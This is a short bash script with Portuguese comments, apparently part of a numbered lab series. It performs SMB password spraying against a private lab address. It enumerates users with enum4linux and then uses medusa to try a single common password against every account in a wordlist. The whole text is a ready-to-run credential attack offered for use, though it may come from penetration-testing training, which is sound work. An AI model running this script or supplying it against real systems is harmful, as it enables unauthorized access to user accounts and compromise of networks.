#!/usr/bin/env bash
# password spraying no smb: uma senha comum contra varios usuarios
# uso: ./04-spraying-smb.sh 192.168.56.101 senha123

set -euo pipefail

ALVO="${1:-192.168.56.101}"
SENHA="${2:-senha123}"
USERS="../wordlists/usuarios-smb.txt"

echo "[*] fase 1 enumerando usuarios do smb"
enum4linux -U "$ALVO" | tee "enum-${ALVO}.txt"

echo "[*] fase 2 testando a senha unica contra todos os usuarios"
# -p minusculo e uma senha so, essa e a ideia do spraying
medusa -h "$ALVO" -U "$USERS" -p "$SENHA" -M smbnt
